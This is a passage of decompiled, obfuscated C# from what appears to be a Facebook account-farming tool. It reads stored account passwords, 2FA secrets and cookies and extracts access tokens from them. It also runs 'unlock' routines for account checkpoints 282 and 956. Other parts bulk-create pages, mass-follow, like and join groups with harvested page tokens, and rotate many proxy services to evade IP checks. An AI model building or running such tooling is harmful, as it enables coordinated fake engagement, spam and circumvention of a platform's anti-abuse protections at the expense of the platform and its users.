		else
		{
			lock (dictionary_21)
			{
				int index = dictionary_21[EA06E23A].smethod_6();
				text2 = dictionary_21[EA06E23A][index];
				dictionary_21[EA06E23A].RemoveAt(index);
			}
		}
		string text3 = "";
		if (!text.StartsWith("https"))
		{
			text3 = "https://www.facebook.com/" + text;
		}
		text3 += "/reviews";
		bool flag2 = false;
		do
		{
			a00DA00E_0.method_14(text3);
			if (flag2)
			{
				break;
			}
			flag2 = true;
			a00DA00E_0.method_48();
		}
		while (a00DA00E_0.B33FF529() == 1);
		a00DA00E_0.method_54();
		bool flag3 = a00DA00E_0.method_95(text2);
		if (flag && !flag3)
		{
			lock (dictionary_21)
			{
				dictionary_21[EA06E23A].Add(text2);
			}
		}
		a00DA00E_0.method_49();
		return flag3 ? 1 : 0;
	}

	private bool method_15(int int_3, string B1A441B0, GClass8 gclass8_0, string string_2, int int_4)
	{
		string text = method_132(int_3, "cUid");
		string text2 = method_132(int_3, "cPassword");
		string text3 = method_132(int_3, "cFa2");
		string text4 = method_132(int_3, "cCookies");
		string text5 = method_132(int_3, "cToken");
		bool result = false;
		string text6 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36";
		string text8;
		if (gclass8_0.method_5("Unlock282An") || gclass8_0.method_5("Unlock956An"))
		{
			result = true;
			method_123(int_3, "Checking...");
			method_18(int_3, B1A441B0, text4, string_2, int_4);
			string text7 = method_130(int_3);
			if (!(text7 == "No login!"))
			{
				if (gclass8_0.method_5("Unlock282An") && text7.Contains("282"))
				{
					D182BC38 d182BC38_ = new D182BC38(text4, text6, string_2, int_4);
					method_23(int_3, B1A441B0, d182BC38_);
				}
				else if (gclass8_0.method_5("Unlock956An") && (text7.Contains("956") || text7.Contains("login")))
				{
					D182BC38 d182BC38_2 = new D182BC38(text4, text6, string_2, int_4);
					method_24(int_3, B1A441B0, d182BC38_2);
				}
			}
		}
		else
		{
			if (gclass8_0.method_5("GetTokenEAAAAU"))
			{
				result = true;
				string string_3 = "Get Token fail!";
				if (GClass21.smethod_0("configGetToken").method_5("ckbCheckWall"))
				{
					method_123(int_3, "Check wall...");
					if (ADBF772A.smethod_5(text).StartsWith("0|"))
					{
						method_123(int_3, "Get Token fail (Wall die)!");
						method_124(int_3, "Die");
						goto IL_133f;
					}
				}
				method_123(int_3, "Get Token...");
				if (GClass21.smethod_0("configGetToken").method_4("cbbRunBy") == 1 || GClass21.smethod_0("configGetToken").method_4("cbbRunBy") == 2)
				{
					text5 = ((GClass21.smethod_0("configGetToken").method_4("cbbGetToken") != 0) ? GClass6.BE2147BB(text4, string_2, int_4) : GClass6.smethod_6(text4, string_2, int_4));
				}
				if (GClass21.smethod_0("configGetToken").method_4("cbbRunBy") == 0 || (GClass21.smethod_0("configGetToken").method_4("cbbRunBy") == 2 && text5 == ""))
				{
					text5 = ((GClass21.smethod_0("configGetToken").method_4("cbbGetToken") != 0) ? GClass6.smethod_5(text, text2, text3, string_2, int_4) : GClass6.F402CBA6(text, text2, text3, string_2, int_4));
				}
				if (text5 == "Invalid username or password")
				{
					method_123(int_3, "Get Token fail (Sai pass)!");
					goto IL_133f;
				}
				if (text5 != "" && text5 != "|")
				{
					if (text5.Contains("|"))
					{
						text4 = text5.Split('|')[1];
						if (GClass21.smethod_0("configGetToken").method_5("ckbGetCookie"))
						{
							A5325FBA(int_3, "cCookies", text4, "cookie1");
						}
						text5 = text5.Split('|')[0];
					}
					A5325FBA(int_3, "cToken", text5, "token");
					string_3 = "Get Token Success!";
				}
				method_123(int_3, string_3);
			}
			if (gclass8_0.method_5("GetTokenEAAG"))
			{
				result = true;
				string string_4 = "Get Token fail!";
				if (GClass21.smethod_0("configGetToken").method_5("ckbCheckWall"))
				{
					method_123(int_3, "Check wall...");
					if (ADBF772A.smethod_5(text).StartsWith("0|"))
					{
						method_123(int_3, "Get Token fail (Wall die)!");
						method_124(int_3, "Die");
						goto IL_133f;
					}
				}
				method_123(int_3, "Get Token...");
				text5 = GClass6.smethod_7(text4, "", string_2, int_4, text3);
				if (text5.StartsWith("EAAG"))
				{
					A5325FBA(int_3, "cToken", text5, "token");
					string_4 = "Get Token Success!";
				}
				method_123(int_3, string_4);
			}
			if (gclass8_0.method_5("GetTokenEAABs"))
			{
				result = true;
				string string_5 = "Get Token fail!";
				if (GClass21.smethod_0("configGetToken").method_5("ckbCheckWall"))
				{
					method_123(int_3, "Check wall...");
					if (ADBF772A.smethod_5(text).StartsWith("0|"))
					{
						method_123(int_3, "Get Token fail (Wall die)!");
						method_124(int_3, "Die");
						goto IL_133f;
					}
				}
				method_123(int_3, "Get Token...");
				text5 = GClass6.smethod_9(text4, "", string_2, int_4);
				if (text5.StartsWith("EAABs"))
				{
					A5325FBA(int_3, "cToken", text5, "token");
					string_5 = "Get Token Success!";
				}
				method_123(int_3, string_5);
			}
			if (!gclass8_0.method_5("TaoPage"))
			{
				goto IL_0e76;
			}
			result = true;
			text8 = "";
			if (text5.StartsWith("EAAAAU") && !GClass21.smethod_0("configTaoPage").method_5("ckbGetToken"))
			{
				goto IL_05e4;
			}
			method_123(int_3, "Get Token...");
			text5 = GClass6.F402CBA6(text, text2, text3, string_2, int_4);
			if (text5 == "Invalid username or password")
			{
				method_123(int_3, "Get Token fail (Sai pass)!");
			}
			else
			{
				if (!(text5 == "") && !(text5 == "|"))
				{
					text5 = text5.Split('|')[0];
					A5325FBA(int_3, "cToken", text5, "token");
					text8 += " Get Token Success,";
					goto IL_05e4;
				}
				method_123(int_3, "Get Token fail!");
			}
		}
		goto IL_133f;
		IL_0e76:
		if (!gclass8_0.method_5("TaiAnhTuNhom"))
		{
			goto IL_1061;
		}
		result = true;
		string text9 = "";
		if (text5.StartsWith("EAAAAU"))
		{
			goto IL_0f49;
		}
		method_123(int_3, "Get Token...");
		text5 = GClass6.F402CBA6(text, text2, text3, string_2, int_4);
		if (text5 == "Invalid username or password")
		{
			method_123(int_3, "Get Token fail (Sai pass)!");
		}
		else
		{
			if (!(text5 == "") && !(text5 == "|"))
			{
				text5 = text5.Split('|')[0];
				A5325FBA(int_3, "cToken", text5, "token");
				text9 += " Get Token Success,";
				goto IL_0f49;
			}
			method_123(int_3, "Get Token fail!");
		}
		goto IL_133f;
		IL_133f:
		return result;
		IL_111f:
		method_123(int_3, "Bật 2FA...");
		string string_6 = "Bật 2fa fail!";
		if (text5.Trim() != "")
		{
			string text10 = GClass6.A6980434($"Enable2FA('{text2}','{text4}','{text5}','{string_2}',{int_4})");
			if (text10 != "")
			{
				A5325FBA(int_3, "cFa2", text10, "fa2");
				string_6 = "Bật 2fa Success!";
			}
		}
		method_123(int_3, string_6);
		goto IL_11ac;
		IL_05e4:
		string text11 = "";
		if (GClass21.smethod_0("configTaoPage").method_5("ckbTaoPage"))
		{
			method_123(int_3, "Ta\u0323o page...");
			int num = GClass21.smethod_0("configTaoPage").method_4("nudSoLuongPage");
			List<string> list = new List<string>();
			for (int i = 0; i < num; i++)
			{
				method_123(int_3, $"Ta\u0323o page: {i + 1}...");
				string text12 = "";
				if (GClass21.smethod_0("configTaoPage").method_5("ckbRandomTen", E09B8081: true))
				{
					string text13 = (from B33C83B9 in Class21.smethod_2()
						orderby Guid.NewGuid()
						select B33C83B9).First();
					string text14 = (from string_0 in Class21.smethod_3()
						orderby Guid.NewGuid()
						select string_0).First().Trim();
					string text15 = (from string_0 in Class21.smethod_4()
						orderby Guid.NewGuid()
						select string_0).First();
					text12 = text13 + ((text14 == "") ? " " : (" " + text14 + " ")) + text15;
				}
				else
				{
					text12 = GClass21.smethod_0("configTaoPage").method_3("lstTenPage").smethod_7();
					text12 = text12.smethod_1();
				}
				string text16 = GClass21.smethod_0("configTaoPage").method_3("lstDanhMuc").smethod_7();
				string text17 = GClass6.A6980434($"TaoPageByToken('{text12}', '{text16}', '{text4}', '{text5}', '{string_2}', {int_4})");
				Match match = Regex.Match(text17, "(\\d+)\\|(\\d+)");
				if (match.Success)
				{
					list.Add(text17);
					if (i < num - 1)
					{
						method_123(int_3, $"Ta\u0323o page: {i + 1}, đơ\u0323i {{time}}s...", 5);
					}
					continue;
				}
				string value = Regex.Match(text17, "Toast,.*?\"(.*?)\"").Groups[1].Value;
				value = value.Replace("\\\\", "\\").Replace("\\\\", "\\");
				value = Regex.Unescape(value);
				if (value == "")
				{
					value = Regex.Match(text17, "\"message\": \"(.*?)\"").Groups[1].Value;
				}
				text11 = value;
				break;
			}
			text8 += $" Page: {list.Count},";
		}
		Dictionary<string, string> dictionary = new Dictionary<string, string>();
		if (GClass21.smethod_0("configTaoPage").method_5("ckbFollow"))
		{
			int num2 = 0;
			if (dictionary.Count == 0)
			{
				method_123(int_3, "Get token page...");
				string json = GClass6.A6980434($"GetPageProfile2('{text4}','{text6}','{string_2}',{int_4}, '{text5}')");
				foreach (JToken item in JArray.Parse(json))
				{
					dictionary.Add(item["uid"]!.ToString(), item["token"]!.ToString());
				}
			}
			string text18 = GClass21.smethod_0("configTaoPage").method_1("txtId");
			foreach (KeyValuePair<string, string> item2 in dictionary)
			{
				method_123(int_3, $"Follow: {num2}/{dictionary.Count}...");
				string text19 = GClass6.A6980434($"FollowByToken('{text4}', '{text6}', '{string_2}', {int_4}, '{item2.Value}', '{text18}')");
				if (text19 == "true")
				{
					num2++;
					continue;
				}
				break;
			}
			text8 += $" Follow: {num2},";
		}
		if (GClass21.smethod_0("configTaoPage").method_5("ckbLikePage"))
		{
			int num3 = 0;
			if (dictionary.Count == 0)
			{
				method_123(int_3, "Get token page...");
				string json2 = GClass6.A6980434($"GetPageProfile2('{text4}','{text6}','{string_2}',{int_4}, '{text5}')");
				foreach (JToken item3 in JArray.Parse(json2))
				{
					dictionary.Add(item3["uid"]!.ToString(), item3["token"]!.ToString());
				}
			}
			string text20 = GClass21.smethod_0("configTaoPage").method_1("txtPageId");
			string text21 = GClass6.A6980434($"GetPageId('','','{string_2}',{int_4},'{text20}')");
			if (text21 == "")
			{
				text21 = GClass6.A6980434($"GetPageId('{text4}','','{string_2}',{int_4},'{text20}')");
			}
			if (text21 != "")
			{
				foreach (KeyValuePair<string, string> item4 in dictionary)
				{
					method_123(int_3, $"Like page: {num3}/{dictionary.Count}...");
					string text22 = GClass6.A6980434($"LikePageByToken('{text4}', '{text6}', '{string_2}', {int_4}, '{item4.Value}', '{text20}')");
					if (text22 == "true")
					{
						num3++;
						continue;
					}
					break;
				}
			}
			text8 += $" Like page: {num3},";
		}
		if (GClass21.smethod_0("configTaoPage").method_5("ckbJoinGroup"))
		{
			int num4 = 0;
			if (dictionary.Count == 0)
			{
				method_123(int_3, "Get token page...");
				string json3 = GClass6.A6980434($"GetPageProfile2('{text4}','{text6}','{string_2}',{int_4}, '{text5}')");
				foreach (JToken item5 in JArray.Parse(json3))
				{
					dictionary.Add(item5["uid"]!.ToString(), item5["token"]!.ToString());
				}
			}
			string text23 = GClass21.smethod_0("configTaoPage").method_1("txtGroupId");
			foreach (KeyValuePair<string, string> item6 in dictionary)
			{
				method_123(int_3, $"Join group: {num4}/{dictionary.Count}...");
				string text24 = GClass6.A6980434($"JoinGroupByToken('{text4}', '{text6}', '{string_2}', {int_4}, '{item6.Value}', '{text23}', '{item6.Key}')");
				if (text24 == "true")
				{
					num4++;
					continue;
				}
				break;
			}
			text8 += $" Join group: {num4},";
		}
		method_123(int_3, text8.Trim().TrimEnd(',') + ((text11 == "") ? "" : (" (" + text11 + ") ")) + "!");
		goto IL_0e76;
		IL_1061:
		if (!gclass8_0.method_5("Bat2FA"))
		{
			goto IL_11ac;
		}
		result = true;
		if (text5.StartsWith("EAAAAU"))
		{
			goto IL_111f;
		}
		method_123(int_3, "Get Token...");
		text5 = GClass6.F402CBA6(text, text2, text3, string_2, int_4);
		if (text5 == "Invalid username or password")
		{
			method_123(int_3, "Get Token fail (Sai pass)!");
		}
		else
		{
			if (!(text5 == "") && !(text5 == "|"))
			{
				text5 = text5.Split('|')[0];
				A5325FBA(int_3, "cToken", text5, "token");
				goto IL_111f;
			}
			method_123(int_3, "Get Token fail!");
		}
		goto IL_133f;
		IL_0f49:
		method_123(int_3, "Ta\u0309i a\u0309nh...");
		string text25 = "";
		lock (CB335A93)
		{
			text25 = CB335A93.Dequeue();
		}
		int num5 = GClass21.smethod_0("configTaiAnhTuNhom").method_4("nudSoLuong");
		string text26 = GClass21.smethod_0("configTaiAnhTuNhom").method_1("txtFolderPath");
		string text27 = GClass6.A6980434(string.Format("DownloadImageFromGroupByToken('{0}',{1},'{2}','{3}','{4}','{5}','{6}','{7}','{8}',{9})", text25, num5, text26.Replace("\\", "\\\\\\\\"), text, text2, text3, text4, text5, string_2, int_4));
		if (text27.Contains("No connection could be made because the target machine actively refused it"))
		{
			text27 = "";
		}
		method_123(int_3, $"Ta\u0309i a\u0309nh xong: {text27.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries).Length}!");
		goto IL_1061;
		IL_11ac:
		if (gclass8_0.method_5("UpAvatar"))
		{
			result = true;
			method_123(int_3, "Up Avatar...");
			string string_7 = "Up Avatar fail!";
			if (text5.Trim() != "")
			{
				D182BC38 d182BC = new D182BC38("", "", string_2, int_4);
				string text28 = "";
				try
				{
					text28 = d182BC.method_0("https://graph.facebook.com/me/photos?access_token=" + text5, "url=" + new D182BC38().DEA5CE91("https://download.minsoftware.vn/photos/"));
					if (text28 != "")
					{
						JObject jObject = JObject.Parse(text28);
						string text29 = jObject["id"]!.ToString();
						text28 = d182BC.method_0("https://graph.facebook.com/me/picture?access_token=" + text5, "focus_y=0.49902534&focus_x=0.5&photo=" + text29 + "&no_feed_story=false&locale=en_US&client_country_code=VN&fb_api_req_friendly_name=set_cover_photo&fb_api_caller_class=SetCoverPhotoHandlerImpl");
						if (text28 != "")
						{
							string_7 = "Up Avatar Success!";
						}
					}
				}
				catch (Exception)
				{
					text28 = d182BC.httpRequest_0.Response.ToString();
				}
			}
			method_123(int_3, string_7);
		}
		if (gclass8_0.method_5("KichHoatPageVhh"))
		{
			result = true;
			method_123(int_3, "Active Page...");
			string text30 = GClass6.A6980434($"ActivePageProfile('{text4}','','{string_2}',{int_4},'')");
			method_123(int_3, "Active Page " + ((text30 == "true") ? "success" : "fail") + "!");
		}
		goto IL_133f;
	}

	private A00DA00E E53C74AB(int int_3, string F3B7E01F, GClass8 gclass8_0, int int_4, string string_2, int int_5)
	{
		A00DA00E a00DA00E = new A00DA00E();
		method_123(int_3, F3B7E01F + GClass18.EB2AF72C("Chờ đến lượt..."));
		lock (object_0)
		{
			if (!E638E032.smethod_3())
			{
				if (int_0 > 0)
				{
					D6AECB1B(int_3, F3B7E01F + GClass18.EB2AF72C("Mở tri\u0300nh duyê\u0323t sau") + " {time}s...", GClass21.smethod_0("configGeneral").method_4("nudDelayOpenChromeFrom", 1), GClass21.smethod_0("configGeneral").method_4("nudDelayOpenChromeTo", 1));
				}
				else
				{
					int_0++;
				}
				goto IL_00c7;
			}
			method_123(int_3, F3B7E01F + GClass18.EB2AF72C("Đã dừng!"));
		}
		goto IL_0802;
		IL_00c7:
		method_123(int_3, F3B7E01F + GClass18.EB2AF72C("Đang mơ\u0309 tri\u0300nh duyê\u0323t..."));
		string text = "data:,";
		Point point_;
		Point point_2;
		if (gclass8_0.method_5("OpenBrowser"))
		{
			text = "";
			if (GClass21.smethod_0("configOpenBrowser").method_5("ckbAddChromeIntoForm"))
			{
				point_ = new Point(-1000, 0);
				point_2 = new Point(GClass21.smethod_0("configOpenBrowser").method_4("nudWidthChrome") + 16, GClass21.smethod_0("configOpenBrowser").method_4("nudHeighChrome"));
			}
			else
			{
				point_ = GClass6.smethod_51(int_4, GClass21.smethod_0("configOpenBrowser").method_4("cbbColumnChrome", 3), GClass21.smethod_0("configOpenBrowser").method_4("cbbRowChrome", 2));
				point_2 = GClass6.A9BF321D(GClass21.smethod_0("configOpenBrowser").method_4("cbbColumnChrome", 3), GClass21.smethod_0("configOpenBrowser").method_4("cbbRowChrome", 2));
			}
		}
		else if (GClass21.smethod_0("configGeneral").method_5("ckbAddChromeIntoForm"))
		{
			if (text == "")
			{
				point_ = new Point(-1000, 0);
				point_2 = new Point(GClass21.smethod_0("configGeneral").method_4("nudWidthChrome") + 16, GClass21.smethod_0("configGeneral").method_4("nudHeighChrome") + 132);
			}
			else
			{
				point_ = new Point(-1000, 0);
				point_2 = new Point(GClass21.smethod_0("configGeneral").method_4("nudWidthChrome") + 33, GClass21.smethod_0("configGeneral").method_4("nudHeighChrome") + 39);
			}
		}
		else
		{
			point_ = GClass6.smethod_51(int_4, GClass21.smethod_0("configGeneral").method_4("cbbColumnChrome", 3), GClass21.smethod_0("configGeneral").method_4("cbbRowChrome", 2));
			point_2 = GClass6.A9BF321D(GClass21.smethod_0("configGeneral").method_4("cbbColumnChrome", 3), GClass21.smethod_0("configGeneral").method_4("cbbRowChrome", 2));
		}
		a00DA00E.Point_0 = point_2;
		a00DA00E.Point_1 = point_;
		a00DA00E.A993D784 = text;
		a00DA00E.Boolean_2 = !GClass21.smethod_0("configGeneral").method_5("ckbShowImageInteract");
		if (gclass8_0.method_5("Unlock282"))
		{
			a00DA00E.Boolean_2 = false;
		}
		a00DA00E.int_0 = int_3;
		a00DA00E.String_9 = string_2;
		a00DA00E.Int32_1 = int_5;
		a00DA00E.CCBDF700 = int_3;
		a00DA00E.String_2 = method_132(int_3, "cId");
		a00DA00E.D21BA33B = method_132(int_3, "cUid");
		a00DA00E.String_3 = method_132(int_3, "cPassword");
		a00DA00E.String_4 = method_132(int_3, "cFa2");
		a00DA00E.BBABFCAB = method_132(int_3, "cToken");
		string text2 = method_132(int_3, "cUseragent");
		if (gclass8_0.method_5("Unlock956") && (gclass8_0.method_4("TypeUnlock956") == 2 || gclass8_0.method_4("TypeUnlock956") == 3))
		{
			text2 = "";
		}
		a00DA00E.String_0 = text2;
		string text3 = "";
		string text4 = GClass21.smethod_3();
		if (text4 != "" && a00DA00E.D21BA33B != "")
		{
			text3 = text4 + "\\" + a00DA00E.D21BA33B;
		}
		if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbCreateProfile"))
		{
			text3 = "";
		}
		if (gclass8_0.method_5("OpenBrowser") && !GClass21.smethod_0("configOpenBrowser").method_5("isUseProfile", E09B8081: true))
		{
			text3 = "";
		}
		a00DA00E.String_1 = text3;
		if (gclass8_0.method_5("RecoverPass") && GClass21.smethod_0("configGeneral").method_5("ckbKhongSuDungProfile"))
		{
			a00DA00E.String_1 = "";
		}
		if (gclass8_0.method_5("Unlock956"))
		{
			a00DA00E.D5913FBE = true;
		}
		if (gclass8_0.method_5("OpenBrowser"))
		{
			a00DA00E.Boolean_8 = true;
		}
		if (E638E032.smethod_3())
		{
			method_123(int_3, F3B7E01F + GClass18.EB2AF72C("Đã dừng!"));
		}
		else
		{
			int num = 0;
			while (true)
			{
				var (flag, text5) = a00DA00E.method_0();
				if (flag)
				{
					if (!E638E032.smethod_3())
					{
						if (!GClass21.smethod_0("configGeneral").method_5("ckbKhongCheckIP") && !a00DA00E.method_117())
						{
							a00DA00E.method_31();
							num++;
							if (num >= 3)
							{
								method_123(int_3, F3B7E01F + GClass18.EB2AF72C("Lỗi kết nối proxy!"));
								break;
							}
							continue;
						}
						if (gclass8_0.method_5("OpenBrowser"))
						{
							if (GClass21.smethod_0("configOpenBrowser").method_5("ckbAddChromeIntoForm"))
							{
								fViewChrome.A43A6387.F5911319(a00DA00E.int_0, a00DA00E.Point_0.X, a00DA00E.Point_0.Y - 10);
								fViewChrome.A43A6387.method_0(a00DA00E.E9313927.MainWindowHandle, a00DA00E.int_0, a00DA00E.Point_0.X + 17, a00DA00E.Point_0.Y, -10, 0);
							}
						}
						else if (GClass21.smethod_0("configGeneral").method_5("ckbAddChromeIntoForm"))
						{
							a00DA00E.C2A19D8D = true;
							double num2 = (double)GClass21.smethod_0("configGeneral").method_4("nudChromeScale", 100) * 1.0 / 100.0;
							int num3 = Convert.ToInt32((double)a00DA00E.Point_0.X * num2);
							int num4 = Convert.ToInt32((double)a00DA00E.Point_0.Y * num2);
							if (a00DA00E.A993D784 != "")
							{
								fViewChrome.A43A6387.F5911319(a00DA00E.int_0, num3 - Convert.ToInt32(33.0 * num2), num4 - Convert.ToInt32(39.0 * num2));
								fViewChrome.A43A6387.method_0(a00DA00E.E9313927.MainWindowHandle, a00DA00E.int_0, num3, num4, Convert.ToInt32(-10.0 * num2), Convert.ToInt32(-30.0 * num2));
							}
							else
							{
								fViewChrome.A43A6387.F5911319(a00DA00E.int_0, num3 - 16, num4 - 132);
								fViewChrome.A43A6387.method_0(a00DA00E.E9313927.MainWindowHandle, a00DA00E.int_0, num3 + 17, num4, -10, -125);
							}
						}
						break;
					}
					method_123(int_3, F3B7E01F + GClass18.EB2AF72C("Đã dừng!"));
					break;
				}
				method_123(int_3, F3B7E01F + GClass18.EB2AF72C("Lỗi mở trình duyệt!") + ((text5 != "") ? (" (" + text5 + ")") : ""));
				a00DA00E = null;
				break;
			}
		}
		goto IL_0802;
		IL_0802:
		return a00DA00E;
	}

	private List<FC35DF8E> method_16(ref int int_3)
	{
		List<FC35DF8E> list = new List<FC35DF8E>();
		int num = GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp");
		switch (num)
		{
		case 8:
		{
			List<string> list3 = GClass21.smethod_0("configGeneral").method_3("txtListProxy");
			if (list3.Count != 0)
			{
				for (int j = 0; j < list3.Count; j++)
				{
					list.Add(new Class11(GClass21.smethod_0("configGeneral").method_1("txtServiceURLXProxy"), list3[j], GClass21.smethod_0("configGeneral").method_4("typeProxy"), GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPXProxy")));
				}
				if (list.Count * GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPXProxy") < int_3)
				{
					int_3 = list.Count * GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPXProxy");
				}
			}
			break;
		}
		default:
		{
			List<string> list5 = GClass21.smethod_0("configGeneral").method_3("txtApiKey_" + num);
			int num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIP_" + num, -1);
			if (num2 == -1)
			{
				switch (num)
				{
				case 7:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiProxy");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPTinsoft", 1);
					break;
				case 10:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiKeyTMProxy");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPTMProxy", 1);
					break;
				case 11:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtListProxyv6");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPProxyv6", 1);
					break;
				case 12:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiShopLike");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPShopLike", 1);
					break;
				case 15:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiKeyProxyFb");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPProxyFb", 1);
					break;
				case 16:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiKeyWWProxy");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPWWProxy", 1);
					break;
				case 17:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiKeyKiotProxy");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPKiotProxy", 1);
					break;
				case 18:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiKeyFProxy");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPFProxy", 1);
					break;
				case 19:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiKeyNetProxy");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPNetProxy", 1);
					break;
				case 20:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiKeyRaiProxy");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPRaiProxy", 1);
					break;
				case 21:
					list5 = GClass21.smethod_0("configGeneral").method_3("txtApiKeyNortonProxy");
					num2 = GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPNortonProxy", 1);
					break;
				}
			}
			if (list5.Count != 0)
			{
				for (int l = 0; l < list5.Count; l++)
				{
					list.Add(new Class10(list5[l], num2));
				}
				if (list.Count * num2 < int_3)
				{
					int_3 = list.Count * num2;
				}
			}
			break;
		}
		case 13:
		{
			List<string> list4 = GClass21.smethod_0("configGeneral").method_3("txtApiKeyMinProxy");
			if (list4.Count != 0)
			{
				for (int k = 0; k < list4.Count; k++)
				{
					list.Add(new GClass4(GClass21.smethod_0("configGeneral").method_4("typeMin"), list4[k], GClass21.smethod_0("configGeneral").method_4("typeProxyMin"), GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPMinProxy")));
				}
				if (list.Count * GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPMinProxy") < int_3)
				{
					int_3 = list.Count * GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPMinProxy");
				}
			}
			break;
		}
		case 14:
		{
			List<string> list2 = GClass21.smethod_0("configGeneral").method_3("txtListObcProxy");
			if (list2.Count == 0)
			{
				break;
			}
			list_0 = new List<GClass3>();
			Dictionary<string, List<string>> source = GClass3.smethod_0(GClass21.smethod_0("configGeneral").method_1("txtLinkWebObcProxy"));
			for (int i = 0; i < list2.Count; i++)
			{
				string string_0 = list2[i].Split(':')[1];
				string key = source.FirstOrDefault((KeyValuePair<string, List<string>> F919EEAE) => F919EEAE.Value.Contains(string_0)).Key;
				if (!string.IsNullOrEmpty(key))
				{
					GClass3 gClass = GClass3.smethod_1(list_0, key);
					if (gClass == null)
					{
						gClass = new GClass3(key);
						list_0.Add(gClass);
					}
					A33C3A1C a33C3A1C = new A33C3A1C(GClass21.smethod_0("configGeneral").method_1("txtLinkWebObcProxy"), list2[i], 0, GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPObcProxy"), key);
					list.Add(a33C3A1C);
					gClass.method_0(a33C3A1C);
				}
			}
			if (list.Count * GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPObcProxy") < int_3)
			{
				int_3 = list.Count * GClass21.smethod_0("configGeneral").method_4("nudLuongPerIPObcProxy");
			}
			break;
		}
		case 0:
		case 1:
		case 2:
		case 9:
			list = null;
			break;
		}
		return list;
	}

	private bool D98E5B22(int int_3, ref string string_2, ref int int_4, ref string string_3, ref Class11 EAAA8523, ref Class10 class10_0, ref GClass4 gclass4_0, ref A33C3A1C AB38119B)
	{
		int num = GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp");
		string text = "";
		while (true)
		{
			IL_0ccf:
			bool flag4;
			int num2;
			switch (num)
			{
			case 8:
				method_123(int_3, "Get Proxy...");
				lock (A4B41126)
				{
					if (GClass21.smethod_0("configGeneral").method_4("typeRunXproxy") == 0)
					{
						while (!E638E032.smethod_3())
						{
							EAAA8523 = null;
							while (!E638E032.smethod_3())
							{
								foreach (Class11 item in B793048A)
								{
									if (item.bool_0 && (EAAA8523 == null || item.D99C1A3B < EAAA8523.D99C1A3B))
									{
										EAAA8523 = item;
									}
								}
								if (EAAA8523.D99C1A3B != EAAA8523.int_1)
								{
									break;
								}
							}
							if (E638E032.smethod_3())
							{
								break;
							}
							if (EAAA8523.bool_0)
							{
								bool flag = false;
								if (EAAA8523.D99C1A3B > 0)
								{
									flag = true;
								}
								else
								{
									switch (EAAA8523.method_1())
									{
									case 0:
										EAAA8523.bool_0 = false;
										break;
									case 1:
										flag = true;
										break;
									}
								}
								if (flag)
								{
									string_2 = EAAA8523.FB023FBE;
									int_4 = EAAA8523.int_0;
									EAAA8523.C8BD3183++;
									EAAA8523.D99C1A3B++;
									break;
								}
							}
							else
							{
								EAAA8523.bool_0 = false;
							}
						}
					}
					else
					{
						while (!E638E032.smethod_3())
						{
							EAAA8523 = null;
							List<Class11> list = new List<Class11>();
							foreach (Class11 item2 in B793048A)
							{
								if (item2.bool_0)
								{
									if (item2.D99C1A3B < item2.int_1)
									{
										list.Add(item2);
									}
									else if (item2.C8BD3183 == 0)
									{
										item2.method_0();
										item2.D99C1A3B = 0;
									}
								}
							}
							for (int i = 0; i < list.Count; i++)
							{
								if (list[i].method_2(0))
								{
									EAAA8523 = list[i];
									break;
								}
							}
							if (EAAA8523 != null)
							{
								string_2 = EAAA8523.FB023FBE;
								int_4 = EAAA8523.int_0;
								EAAA8523.C8BD3183++;
								EAAA8523.D99C1A3B++;
								break;
							}
						}
					}
					if (E638E032.smethod_3())
					{
						break;
					}
					if (GClass21.smethod_0("configGeneral").method_4("nudDelayCheckIP") > 0)
					{
						method_123(int_3, string_3 + "Delay after change ip {time}s...", GClass21.smethod_0("configGeneral").method_4("nudDelayCheckIP"));
					}
					bool flag2 = true;
					if (!GClass21.smethod_0("configGeneral").method_5("ckbKhongCheckIP"))
					{
						string_3 = "(IP: " + string_2 + ") ";
						method_123(int_3, string_3 + "Check IP...");
						text = GClass6.smethod_53(string_2, int_4);
						if (text == "")
						{
							EAAA8523.bool_0 = false;
							flag2 = false;
						}
					}
					if (!flag2)
					{
						EAAA8523.C8BD3183--;
						EAAA8523.D99C1A3B--;
						continue;
					}
					goto case 0;
				}
			default:
				method_123(int_3, "Get Proxy...");
				lock (A4B41126)
				{
					while (!E638E032.smethod_3())
					{
						class10_0 = null;
						while (!E638E032.smethod_3())
						{
							foreach (Class10 item3 in B793048A)
							{
								if (class10_0 == null || item3.int_1 < class10_0.int_1)
								{
									class10_0 = item3;
								}
							}
							if (class10_0.int_1 != class10_0.E13A7A0D)
							{
								break;
							}
						}
						if (E638E032.smethod_3())
						{
							break;
						}
